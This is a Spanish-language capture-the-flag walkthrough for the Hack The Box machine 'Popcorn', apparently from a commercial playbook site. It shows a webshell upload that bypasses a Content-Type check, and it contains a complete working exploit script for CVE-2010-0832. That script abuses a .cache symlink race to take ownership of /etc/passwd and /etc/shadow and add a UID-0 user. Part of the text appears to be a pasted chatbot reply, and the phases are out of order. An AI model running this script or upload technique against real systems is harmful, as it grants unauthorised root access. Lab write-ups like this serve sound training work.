# ⚡ SecLabs Playbook: Popcorn

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Popcorn** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Popcorn` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | CVE-2010-0832 |
| **Initial Entry** | Torrent Hoster File Upload (Content-Type Bypass) |
| **Escalation Path** | PAM MOTD Local Root (CVE-2010-0832) |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Torrent Hoster File Upload (Content-Type Bypass) |
| **04** | **Privilege Escalation** | PAM MOTD Local Root (CVE-2010-0832) |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

---

### Phase 1: Reconnaissance & Port Scanning

El escaneo revela 2 puertos TCP abiertos: 22 (SSH) y 80 (HTTP Apache).

![step_01.png](./images/step_01.png)

### Phase 2: Vulnerability Analysis & Attack Surface Mapping

Mediante directory fuzzing se descubre `/torrent`, una aplicacion de **Torrent Hoster** que permite subir y compartir archivos torrent.

![step_02.png](./images/step_02.png)

### Phase 3: Exploitation & Initial Foothold

La aplicacion filtra las subidas usando la cabecera **Content-Type**. Se sube un torrent valido y luego se modifica la imagen del screenshot, subiendo un archivo PHP malicioso interceptando la peticion con Burp Suite y cambiando el Content-Type a `image/png`.

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

Esto permite ejecutar comandos como **www-data** a traves del webshell PHP subido.

![step_06.png](./images/step_06.png)

### Phase 5: Proof of Compromise & Flag Capture

#### User Proof Flag Verification

![step_07.png](./images/step_07.png)

### Phase 4: Local Privilege Escalation & Host Dominance

El sistema es Ubuntu 9.10, vulnerable to **CVE-2010-0832** (PAM MOTD local root). This vulnerability permite a un usuario normal obtener ownership de archivos arbitrarios mediante un symlink race condition en el directorio `.cache` durante el login SSH. Se abusa de esto para obtener escritura en `/etc/passwd` y `/etc/shadow`, creando un usuario con UID 0 y obteniendo shell como root.

![step_08.png](./images/step_08.png)

#### Root / System Proof Flag Verification

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

> 
> 
> 
> ### 0) Arregla `authorized_keys` y permisos (como `www-data`)
> 
> ```bash
> bash
> CopiarEditar
> cd /var/www/.ssh
> # corrige nombre si lo rompiste sin querer
> [ -f authorized_keyssh ] && mv authorized_keyssh authorized_keys
> 
> # asegúrate de que exista y tenga la pública dentro
> [ -f authorized_keys ] || touch authorized_keys
> grep -F "$(cat hola.pub)" authorized_keys >/dev/null || cat hola.pub >> authorized_keys
> 
> # permisos estrictos
> chmod 700 /var/www/.ssh
> chmod 600 hola hola.pub authorized_keys
> chmod go-w /var/www
> 
> ```
> 
> Prueba que la clave entra (MUY importante especificar el usuario):
> 
> ```bash
> bash
> CopiarEditar
> ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
>     -o IdentitiesOnly=yes -i /var/www/.ssh/hola www-data@localhost true
> 
> ```
> 
> Si **pide password**, pasa a verbose:
> 
> ```bash
> bash
> CopiarEditar
> ssh -vvv -o IdentitiesOnly=yes -i /var/www/.ssh/hola www-data@localhost true
> 
> ```
> 
> (y pásame las líneas de `Offering public key` / `Authentication` si falla).
> 
> ---
> 
> ### 1) Reemplaza **TODO** tu `14339.sh` por esto
> 
> ```bash
> bash
> CopiarEditar
> #!/bin/bash
> # Ubuntu PAM MOTD local root (CVE-2010-0832) – versión usando clave existente
> 
> set -e
> 
> P='toor:x:0:0:root:/root:/bin/bash'
> S='toor:$6$tPuRrLW7$m0BvNoYS9FEF9/Lzv6PQospujOKt0giv.7JNGrCbWC1XdhmlbnTWLKyzHz.VZwCcEcYQU5q2DLX.cI7NQtsNz1:14798:0:99999:7:::'
> 
> echo "[*] Ubuntu PAM MOTD local root"
> 
> KEY="/var/www/.ssh/hola"
> 
> # prerequisitos básicos
> command -v ssh >/dev/null 2>&1 || { echo "[-] ssh requerido"; exit 1; }
> ps -u root | grep -q sshd || { echo "[-] sshd debe estar corriendo"; exit 1; }
> [ -r "$KEY" ] || { echo "[-] No puedo leer clave $KEY"; exit 1; }
> 
> backup() {
>     [ -e "$1" ] && [ -e "$1".bak ] && rm -rf "$1".bak
>     [ -e "$1" ] || return 0
>     mv "$1"{,.bak} || return 1
>     echo "[*] Backuped $1"
> }
> restore() {
>     [ -e "$1" ] && rm -rf "$1"
>     [ -e "$1".bak ] || return 0
>     mv "$1"{.bak,} || return 1
>     echo "[*] Restored $1"
> }
> own() {
>     [ -e ~/.cache ] && rm -rf ~/.cache
>     ln -s "$1" ~/.cache || return 1
>     echo "[*] spawn ssh"
>     ssh -o 'NoHostAuthenticationForLocalhost yes' \
>         -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
>         -o IdentitiesOnly=yes -i "$KEY" www-data@localhost true
>     [ -w "$1" ] || { echo "[-] Own $1 failed"; restore ~/.cache; exit 1; }
>     echo "[+] owned: $1"
> }
> 
> backup ~/.cache || { echo "[-] No pude hacer backup de ~/.cache"; exit 1; }
> own /etc/passwd && echo "$P" >> /etc/passwd
> own /etc/shadow && echo "$S" >> /etc/shadow
> restore ~/.cache || { echo "[-] No pude restaurar ~/.cache"; exit 1; }
> 
> echo "[+] Success! Usa password 'toor' para root (temporal)"
> su -c "sed -i '/toor:/d' /etc/{passwd,shadow}; chown root: /etc/{passwd,shadow}; \
>   chgrp shadow /etc/shadow; nscd -i passwd >/dev/null 2>&1 || true; bash" toor
> 
> ```
>

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Torrent Hoster File Upload (Content-Type Bypass)** | Deploy vendor security patches, disable PHP execution in static folders, and implement reverse proxy rate limits. | `curl -I -s -o /dev/null -w "HTTP Status: %{http_code}" http://$TARGET_IP/uploads/shell.php` |
| **PAM MOTD Local Root (CVE-2010-0832)** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Torrent Hoster File Upload (Content-Type Bypass)) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (PAM MOTD Local Root (CVE-2010-0832)) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
